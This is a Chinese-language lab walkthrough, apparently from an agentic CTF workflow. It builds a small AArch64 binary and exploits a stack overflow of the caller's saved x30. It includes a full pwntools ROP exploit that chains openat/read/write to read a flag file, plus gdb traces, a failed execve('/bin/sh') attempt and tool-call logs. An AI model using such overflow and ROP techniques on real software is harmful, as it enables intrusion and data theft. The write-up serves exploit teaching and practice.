# 演练：AArch64 两帧溢出 → 覆盖 x30 → openat/read/write 打出 flag

> 全程在 WSL Kali 上真跑：`qemu-aarch64` 11.1.2 + `gdb-multiarch` 17.1 + pwntools。
> 每个回显都是本机原始输出（含失败路径），不是"示意"。

---

## 0. 题面与产物

目标是一个**手搓的 AArch64 静态 ELF**（`/tmp/aarch64_rop`，536 bytes，sha256 `cf5e9904768fd4e67f07764765483c05255ca18e7f9231cfc1565a3bef351bf4`），
由 keystone 逐条编码 + 手写 ELF 头生成——本机没有交叉工具链，这样做反而能把"每一格偏移"钉死。
完整复刻脚本见 §8，任何人可原样重建出同一个二进制。

`handoff.json` 关键片段（由 `re-to-pwn-handoff` 的 `handoff-prep` 口径填写，字段名照契约）：

```json
{
  "file": "/tmp/aarch64_rop", "size": 536,
  "sha256": "cf5e9904768fd4e67f07764765483c05255ca18e7f9231cfc1565a3bef351bf4",
  "arch": "AArch64", "machine_id": 183, "bits": 64, "endian": "little",
  "elf_class": "ELF64", "osabi": "UNIX - System V",
  "type": "EXEC", "pie": false, "entry": "0x400078", "imagebase": "0x400000",
  "interp": null,
  "needed": [],
  "protections": {"nx": false, "pie": false, "canary": false, "relro": "none",
                  "fortify": false, "got_writable": false, "got_addr": null,
                  "evidence": ["无 PT_GNU_STACK → 段 RWX", "无 PT_INTERP → 静态",
                               "无 .symtab/.dynsym", "无 .rela.plt"]},
  "seccomp": {"verdict": "absent", "hits": [], "advice": "无 seccomp：可直接 syscall ORW"},
  "next_actions": ["qemu-aarch64 -g 1234 /tmp/aarch64_rop", "cyclic 实测 x30 偏移"]
}
```

`checksec` 实测（`checksec --file=/tmp/aarch64_rop`）：

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY	Fortified	Fortifiable	FILE
No RELRO        No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   No Symbols	  No	0		0		/tmp/aarch64_rop
```

`readelf -h` 实测：

```
  Class:                             ELF64
  Data:                              2's complement, little endian
  Type:                              EXEC (Executable file)
  Machine:                           AArch64
  Entry point address:               0x400078
  Flags:                             0x0
  Number of program headers:         1
```

判定：**静态 + NX 关 + 无符号表 + 无 section header**。静态意味着没有 libc 可泄露（`ret2libc` 整条路线报废），
NX 关意味着理论上可以跳栈上 shellcode，但 AArch64 上写 shellcode 要自己处理 sp 对齐，还不如 ROP——所以路线定成 **syscall ORW**。

---

## 1. 静态定位：漏洞点在哪

`vuln` 函数（`0x40008c`）的实测反汇编（`gdb-multiarch` attach 到 qemu stub 后 `x/13i`）：

```
   0x40008c:	stp	x29, x30, [sp, #-48]!
   0x400090:	mov	x29, sp
   0x400094:	mov	x0, #0x0                   	// #0
   0x400098:	add	x1, sp, #0x10
   0x40009c:	mov	x2, #0x200                 	// #512
   0x4000a0:	mov	x8, #0x3f                  	// #63  __NR_read
   0x4000a4:	svc	#0x0
   0x4000a8:	ldp	x29, x30, [sp], #48
   0x4000ac:	ret
   0x4000b0:	ldp	x0, x1, [sp], #16
   0x4000b4:	ldp	x2, x3, [sp], #16
   0x4000b8:	ldp	x29, x30, [sp], #16
   0x4000bc:	ret
```

四段链（输入源 → 长度 → 拷贝点 → 覆盖目标）逐段落地：

| 段 | 地址/表达式 | 证据 |
| --- | --- | --- |
| ① 输入源 | `svc #0`，x8=63(read)，x0=0(stdin) | `0x4000a0`-`0x4000a4` |
| ② 长度 | `mov x2, #0x200`（512）@`0x40009c` | 512 ≫ 帧内 0x30 |
| ③ 拷贝点 | `add x1, sp, #0x10` → buf = `sp+0x10` | `0x400098` |
| ④ 覆盖目标 | 帧只有 0x30，buf 在 `sp+0x10` → 前向溢出越过本帧，踩到**调用者** `_start` 的 saved x29/x30 | §2 实测 |

关键认知（源码/反汇编"看着像 X，实测是 Y"）：**saved x29/x30 在 `[sp+0]`/`[sp+8]`，位于缓冲区下方**，
所以这不是"覆盖自己的返回地址"，而是"覆盖上一层的返回地址"。加上 `ldp x29, x30, [sp], #0x30`
会一次性把 sp 推 0x30，链子的第一格落在 `buf+0x50` 而不是 `x30 槽 +8`。

---

## 2. 动态实测：偏移只有 cyclic 说了算

```bash
python3 -c "from pwn import *; open('/tmp/pat.bin','wb').write(cyclic(0x200))"
qemu-aarch64 -g 1237 /tmp/aarch64_rop < /tmp/pat.bin &
gdb-multiarch -q -batch /tmp/aarch64_rop -ex 'set architecture aarch64' -ex 'set confirm off' \
  -ex 'target remote :1237' -ex 'continue' -ex 'p/x $pc' -ex 'p/x $x30' -ex 'p/x $sp'
```

三次独立运行的实测（`$2`=x30、`$3`=x29，`$1` 是 $pc 同一值被 egrep 过滤）：

```
Program received signal SIGSEGV, Segmentation fault.
$2 = 0x6161616c6161616b
$3 = 0x6161616a61616169
$4 = 0x73c8349fe0f0
--- 第二次 ---
$2 = 0x6161616c6161616b
$3 = 0x6161616a61616169
$4 = 0x755c679fe0f0
--- 第三次 ---
$2 = 0x6161616c6161616b
$3 = 0x6161616a61616169
$4 = 0x7121597fe0f0
```

`x30`/`x29` 三次**完全一致**，`$sp` 三次不同（qemu-user 不模拟映像 ASLR，但栈跟宿主 ASLR 走）。
`cyclic -l` 反查：

```
off 0x20  -> b'eaaaaaaa'
off 0x28  -> b'faaaaaaa'
```

（上面 gdb 里的 `kaaalaaa` = 0x61616c6161616b 是 `cyclic(n=4)` 的第 10 个 4 字节块 → 偏移 `0x28`；
`iaaajaaa` = 第 8 块 → `0x20`。`cyclic_find(p[0x20:0x24])` 与 `cyclic_find(p[0x28:0x2c])` 分别返回 0x20 / 0x28。）

**偏移公式**（写进 canvas_meta 的那一行）：

```
x29_off = (vuln_frame 0x30 + 0x00) - buf_off 0x10 = 0x20
x30_off = (vuln_frame 0x30 + 0x08) - buf_off 0x10 = 0x28   ← 覆盖点
chain_off = (vuln_frame 0x30 + caller_frame 0x30) - buf_off 0x10 = 0x50  ← epilogue 之后 sp 的位置
```

`chain_off` 必须单算：`_start` 的 epilogue 是 `ldp x29, x30, [sp], #0x30`，一次推 0x30，
所以第一格 gadget 从 `buf+0x50` 开始，`x30 槽（0x28..0x2f）` 与它之间隔着 0x20 字节的空隙。

---

## 3. 链子：AArch64 的 `ret` 不从栈取地址

第一个版本我按 x86 直觉写：`p64(G_OPEN)` 后面直接跟参数，再跟下一个 gadget 地址。
结果 gdb 里断点**反复命中同一处**，`x0` 还是上一跳的值：

```
Breakpoint 1, 0x00000000004000bc in ?? ()
== hit g_open ==
x0             0x200               0x200
x8             0x3f                0x3f
x30            0x4000bc            0x4000bc
```

根因：AArch64 的 `ret` 是 `br x30`，**不会 pop 栈**。`g_open` 结尾那条 `ret` 用的还是同一个 x30 → 原地打转。
修法：每个 gadget 都必须以 `ldp x29, x30, [sp], #0x10 ; ret` 收尾，让 x30 从栈上**重新装填**。
于是每跳占 6 个 qword：`[a0][a1][a2][a3][x29][x30]`。

修好后的实测（三跳全命中，注意 `x0` 在第二跳已经是 `openat` 的返回值）：

```
Breakpoint 1, 0x00000000004000c0 in ?? ()
== 1st hop: g_open @0x4000c0 ==
x0  0x200      x1  0x739e77fff0a0   x2  0x200   x3  0x0   x8  0x3f
sp  0x739e77fff0f0            x30 0x4000c0
0x739e77fff0f0: 0xffffffffffffff9c  0x0000000000400108
0x739e77fff100: 0x0000000000000000  0x0000000000000000
0x739e77fff110: 0x0000000000000000  0x00000000004000d8   <- 下一跳的 x30

Breakpoint 2, 0x00000000004000d8 in ?? ()
== 2nd hop: g_read @0x4000d8 ==
x0  0x6                x8  0x38      sp  0x739e77fff120   x30 0x4000d8

Breakpoint 3, 0x00000000004000f0 in ?? ()
== 3rd hop: g_write @0x4000f0 ==
x0  0xffffffffffffff95  x1  0x400118  x2  0x40  x8  0x3f  sp 0x739e77fff150  x30 0x4000f0
```

两个必须记下来的现场事实：

1. **`openat` 返回的 fd 是 6，不是 3**。带 `-g` 时 qemu 自己占着几个 fd。所以链子里写死 `3` 是脆的
   （本次因为 gdb 那次 `x0=0x6` 正好等于真实 fd 才继续；不带 `-g` 直跑时是 3）。判据：`-strace` 里看 `openat(...) = ?`。
2. **断点下在 gadget 首条指令上时，寄存器还是上一跳的残值**（第 3 跳的 `x0=0xffffffffffffff95`）。
   想读参数就把断点下在 `svc` 那条上，或 `stepi 2`。

---

## 4. 完整 exp

```python
#!/usr/bin/env python3
# AArch64 两帧溢出 → 覆盖 _start 的 saved x30 → openat/read/write 直接 ORW 出 flag
from pwn import *

context.arch = "aarch64"
context.endian = "little"
context.bits = 64
context.log_level = "info"

BIN     = "/tmp/aarch64_rop"
G_OPEN  = 0x4000c0      # ldp x0,x1,[sp],#0x10 ; ldp x2,x3,[sp],#0x10 ; mov x8,#56 ; svc #0 ; ldp x29,x30,[sp],#0x10 ; ret
G_READ  = 0x4000d8      # 同上，x8=63
G_WRITE = 0x4000f0      # 同上，x8=64
PATH    = 0x400108      # "/tmp/flag.txt\0" 就在 .text 末尾（段 RWX）
SCRATCH = 0x400118      # 0x100 字节可写区，read 的落点
OFF_X30 = 0x28          # cyclic 实测：buf(sp+0x10) → _start saved x30
CHAIN   = 0x50          # ldp ...,[sp],#0x30 之后 sp 落在 buf+0x50
AT_FDCWD = 0xffffffffffffff9c   # -100，必须用无符号形式，p64(-100) 会抛异常

pat = cyclic(0x200)
assert cyclic_find(pat[OFF_X30:OFF_X30 + 4]) == OFF_X30, "偏移与 cyclic 不一致，先重测"

# 每跳 6 个 qword：4 个参数 + x29 占位 + x30（下一跳）。这是 AArch64 与 x86 最大的写法差异。
HOP = lambda g, a0, a1, a2, a3: p64(a0) + p64(a1) + p64(a2) + p64(a3) + p64(0) + p64(g)

payload  = b"A" * 0x20          # 填满 buf 到 _start 的 saved x29
payload += p64(0)               # saved x29
payload += p64(G_OPEN)          # saved x30 = 第一跳
payload += b"B" * 0x20          # _start 帧内空隙 0x30..0x4f，sp 不落在这里
payload += HOP(G_READ,  AT_FDCWD, PATH, 0, 0)     # openat(-100, "/tmp/flag.txt", 0, 0)
payload += HOP(G_WRITE, 3, SCRATCH, 0x40, 0)      # read(fd, scratch, 0x40)
payload += HOP(0, 1, SCRATCH, 0x40, 0)            # write(1, scratch, 0x40)；最后一跳 x30=0 收尾

assert len(payload) == CHAIN + 18 * 8                # 0x50 + 0x90 = 0xe0

p = process(["qemu-aarch64", BIN])
p.send(payload.ljust(0x200, b"\x00"))   # read 收满 0x200 才返回，少一个字节就卡住
out = p.recvall(timeout=6).decode(errors="replace")
print("---- recv ----")
print(out)
print("---- hit flag:", "flag{" in out)
```

实测输出（`python3 exp.py`）：

```
[x] Starting local process '/usr/bin/qemu-aarch64'
[+] Starting local process '/usr/bin/qemu-aarch64': pid 4672
[x] Receiving all data
[x] Receiving all data: 0B
[x] Receiving all data: 64B
[x] Receiving all data: 131B
[+] Receiving all data: Done (131B)
[*] Process '/usr/bin/qemu-aarch64' stopped with exit code -11 (SIGSEGV) (pid 4672)
---- recv ----
flag{aarch64_x30_postindex_0x50}
                                         qemu: uncaught target signal 11 (Segmentation fault) - core dumped

---- hit flag: True
```

最后的 SIGSEGV 是**预期**：最后一跳把 `x30` 写成 0，`write` 返回后 `ret` 蹦到 `0x0`。flag 已经在手，
这里不需要"干净退出"（干净退出反而要多写一条 `exit` 链）。

---

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_a64_elf_0x400078", title="证据：AArch64 静态 ELF（入口 0x400078）",
    kind="evidence",
    summary="ELF64/EM_AARCH64/LE/EXEC/无 PT_INTERP；checksec 实测 No RELRO/No canary/NX disabled/No PIE；"
            "qemu-aarch64 直跑，gdb `set architecture aarch64`；sha256 cf5e9904…。",
    parent_ids=["bin_aarch64_rop"], edge_label="leaks",
    original_name="aarch64_rop", semantic_name="static_aarch64_target", address="0x400078",
    extracted_data=[{"label": "machine", "value": "EM_AARCH64(183)"},
                    {"label": "interp", "value": "null", "note": "静态：无 libc 泄露面"},
                    {"label": "checksec", "value": "No RELRO/No canary/NX disabled/No PIE"},
                    {"label": "qemu", "value": "qemu-aarch64"}],
    evidence_path="artifacts/identify_aarch64.json")

canvas_upsert_node(node_id="cap_x30_ovf_0x28", title="能力：两帧溢出 → 可控 x30 @offset 0x28",
    kind="capability",
    summary="vuln 帧 0x30、buf=sp+0x10、read(0,buf,0x200)；前向溢出越过本帧踩到调用者 saved x29(0x20)/x30(0x28)。"
            "cyclic 三次实测 x30=0x6161616c6161616b、x29=0x6161616a61616169，$sp 每次不同（宿主 ASLR）。",
    parent_ids=["sink_vuln_read_0x4000a4"], edge_label="escalates",
    original_name="vuln", semantic_name="caller_x30_overflow", address="0x4000a4",
    extracted_data=[{"label": "x30_off", "value": "0x28", "note": "(0x30+8)-0x10"},
                    {"label": "x29_off", "value": "0x20", "note": "(0x30+0)-0x10"},
                    {"label": "chain_off", "value": "0x50", "note": "ldp x29,x30,[sp],#0x30 推 0x30"},
                    {"label": "align", "value": "16", "note": "未对齐→alignment fault(SIGBUS)"},
                    {"label": "gdb_snap", "value": "$2=0x6161616c6161616b / $3=0x6161616a61616169"}],
    evidence_path="artifacts/identify_aarch64.json")

canvas_upsert_node(node_id="act_orw_chain_0x4000c0", title="动作：openat/read/write 三段 ORW",
    kind="action",
    summary="g_open@0x4000c0 / g_read@0x4000d8 / g_write@0x4000f0，每跳 6 qword（4 参数 + x29 + x30）。"
            "实测 gdb 三跳全命中、读到 flag{aarch64_x30_postindex_0x50}。",
    parent_ids=["cap_x30_ovf_0x28"], edge_label="verifies",
    original_name="build_payload", semantic_name="orw_rop_chain", address="0x4000c0",
    extracted_data=[{"label": "hop_size", "value": "0x30", "note": "6 qword"},
                    {"label": "fd_drift", "value": "6（带 -g）/ 3（直跑）",
                     "note": "-strace 里 openat 的返回值才是真 fd"},
                    {"label": "flag", "value": "flag{aarch64_x30_postindex_0x50}"}],
    evidence_path="artifacts/exp_aarch64.py")

canvas_upsert_node(node_id="find_ret_loop_0x4000bc", title="结论：AArch64 的 ret 不从栈取地址",
    kind="finding",
    summary="第一版把下一跳地址直接铺在栈上 → g_open 的 ret 用同一个 x30，断点反复命中 0x4000bc、x0 不更新。"
            "修法：每个 gadget 以 ldp x29,x30,[sp],#0x10 ; ret 收尾，x30 从栈重装填。",
    parent_ids=["act_orw_chain_0x4000c0"], edge_label="refutes",
    extracted_data=[{"label": "symptom", "value": "断点重复命中、x30 恒 0x4000bc"},
                    {"label": "fix", "value": "gadget 末尾重装填 x30"}],
    evidence_path="artifacts/gdb_aarch64.gdb")

canvas_group_nodes(group_id="grp_crossarch_aarch64", title="利用链：AArch64 两帧溢出 → ORW",
    summary="结构口径 → 两帧溢出能力 → ORW 链，三段闭环；已知收尾必崩 0x0（预期）。",
    member_ids=["ev_a64_elf_0x400078", "cap_x30_ovf_0x28", "act_orw_chain_0x4000c0",
                "find_ret_loop_0x4000bc"],
    parent_ids=["bin_aarch64_rop"], collapsed_default=True)
```

---

## 6. 失败路径（都是真踩过的）

### 6.1 `p64(next_gadget)` 铺在栈上 → 打转

现象：gdb 里 `Breakpoint 1` 反复命中 `0x4000bc`，`x8` 一直是 0x3f，`x0` 一直是 0x200。
定位命令：`x/6i $pc` 看 gadget 尾部有没有 `ldp x29, x30, [sp], #0x10`。
根因：`ret` = `br x30`，栈上那些地址根本没人读。
处置：每跳 6 qword，末位必须重装填 x30。

### 6.2 `execve("/bin/sh")` 必然失败（ENOEXEC）

第一版按 AArch64 标准 shellcode 写了 `mov x8,#221; svc #0` 指向 `/bin/sh`，结果：

```
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
---- hit flag: False
```

定位：`qemu-aarch64 -strace ./aarch64_rop < payload.bin | grep execve` → `execve("/bin/sh") = -8`。
根因：qemu-aarch64 执行的是**宿主**的 `/bin/sh`，那是 x86-64 二进制，内核层面 ENOEXEC。
处置：改 ORW（本 skill 的默认路线）；或往目标里塞一个同架构的静态 `sh`（要交叉工具链）。

### 6.3 fd 写死 3 的隐蔽性

同一份 payload：不带 `-g` 直跑时 `openat` 返回 3，带 `-g` 调试时返回 6。链子里写死 3 会让"带 gdb 调试"和"直跑"出现不同结果，
表现为"gdb 里读得到、直接跑读不到"。判据固定为 `-strace` 里的 `openat(...) = N`。

---

## 7. 验收（三条硬判定）

1. `qemu-aarch64 ./aarch64_rop < pattern.bin` 崩溃点连续三次一致：`x30=0x6161616c6161616b`、`x29=0x6161616a61616169`（`$sp` 允许不同）。
2. `python3 exp.py` 的 `recv` 里出现 `flag{...}`，且 `hit flag: True`。
3. gdb 三跳断点全部命中，且第二跳 `x0` 等于 `openat` 的返回值（本次 6、直跑 3）——这一条证明"链子是活的"，而不是"恰好崩在了能读的地方"。

---

## 8. 附录：目标二进制的复刻脚本（keystone，可逐条核对编码）

```python
#!/usr/bin/env python3
# 手搓 AArch64 静态 ELF（两帧结构 + 自带 syscall gadget 区）。
# 每个 gadget 都以 ldp x29,x30,[sp],#0x10; ret 收尾 —— AArch64 的 ret 用 x30，不从栈取地址。
import struct, os
from keystone import Ks, KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN

ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
def A(src):
    enc, cnt = ks.asm(src)
    assert enc is not None, src
    return bytes(enc)

body, sym = bytearray(), {}
def emit(name, *srcs):
    if name:
        sym[name] = len(body)
    for s in srcs:
        body.extend(A(s))

TAIL = ("ldp x29, x30, [sp], #0x10", "ret")

emit("_start", "stp x29, x30, [sp, #-0x30]!", "mov x29, sp")
sym["bl_slot"] = len(body)
body.extend(b"\x00\x00\x00\x00")                       # bl vuln 占位，最后回填
emit(None, "ldp x29, x30, [sp], #0x30", "ret")
emit("vuln", "stp x29, x30, [sp, #-0x30]!", "mov x29, sp")
emit(None, "mov x0, #0", "add x1, sp, #0x10", "mov x2, #0x200", "mov x8, #63", "svc #0")
emit(None, "ldp x29, x30, [sp], #0x30", "ret")
emit("g_pop", "ldp x0, x1, [sp], #0x10", "ldp x2, x3, [sp], #0x10", *TAIL)
for name, nr in (("g_open", 56), ("g_read", 63), ("g_write", 64)):
    emit(name, "ldp x0, x1, [sp], #0x10", "ldp x2, x3, [sp], #0x10",
         "mov x8, #%d" % nr, "svc #0", *TAIL)

sym["path"] = len(body)
body.extend(b"/tmp/flag.txt\x00")
while len(body) % 8:
    body.append(0)
sym["scratch"] = len(body)
body.extend(b"\x00" * 0x100)

body[sym["bl_slot"]:sym["bl_slot"] + 4] = struct.pack(
    "<I", 0x94000000 | ((sym["vuln"] - sym["bl_slot"]) // 4))   # BL imm26

EHSIZE, PHENTSIZE, PHOFF = 64, 56, 64
TEXT_OFF, BASE = PHOFF + PHENTSIZE, 0x400000
img = bytearray(TEXT_OFF + len(body))
img[0:4] = b"\x7fELF"; img[4], img[5], img[6] = 2, 1, 1
struct.pack_into("<H", img, 0x10, 2)          # ET_EXEC
struct.pack_into("<H", img, 0x12, 183)        # EM_AARCH64
struct.pack_into("<I", img, 0x14, 1)
struct.pack_into("<Q", img, 0x18, BASE + TEXT_OFF + sym["_start"])
struct.pack_into("<Q", img, 0x20, PHOFF)
struct.pack_into("<I", img, 0x30, 0)          # e_flags
struct.pack_into("<H", img, 0x34, EHSIZE)
struct.pack_into("<H", img, 0x36, PHENTSIZE)
struct.pack_into("<H", img, 0x38, 1)          # 1 个 PT_LOAD
struct.pack_into("<I", img, PHOFF + 0, 1)     # PT_LOAD
struct.pack_into("<I", img, PHOFF + 4, 7)     # R|W|X：静态题常这么给，省掉 mprotect
struct.pack_into("<Q", img, PHOFF + 0x10, BASE)
struct.pack_into("<Q", img, PHOFF + 0x18, BASE)
struct.pack_into("<Q", img, PHOFF + 0x20, len(img))
struct.pack_into("<Q", img, PHOFF + 0x28, len(img))
struct.pack_into("<Q", img, PHOFF + 0x30, 0x1000)
img[TEXT_OFF:] = body
open("/tmp/aarch64_rop", "wb").write(bytes(img))
os.chmod("/tmp/aarch64_rop", 0o755)
for k in ("_start", "vuln", "g_open", "g_read", "g_write", "path", "scratch"):
    print("%-8s 0x%x" % (k, BASE + TEXT_OFF + sym[k]))
```

跑一遍就能得到与本演练**同一个**二进制（sha256 一致）：

```
_start   0x400078
vuln     0x40008c
g_pop    0x4000b0
g_open   0x4000c0
g_read   0x4000d8
g_write  0x4000f0
path     0x400108
scratch  0x400118
```

flag 文件自备：`printf 'flag{aarch64_x30_postindex_0x50}\n' > /tmp/flag.txt`。
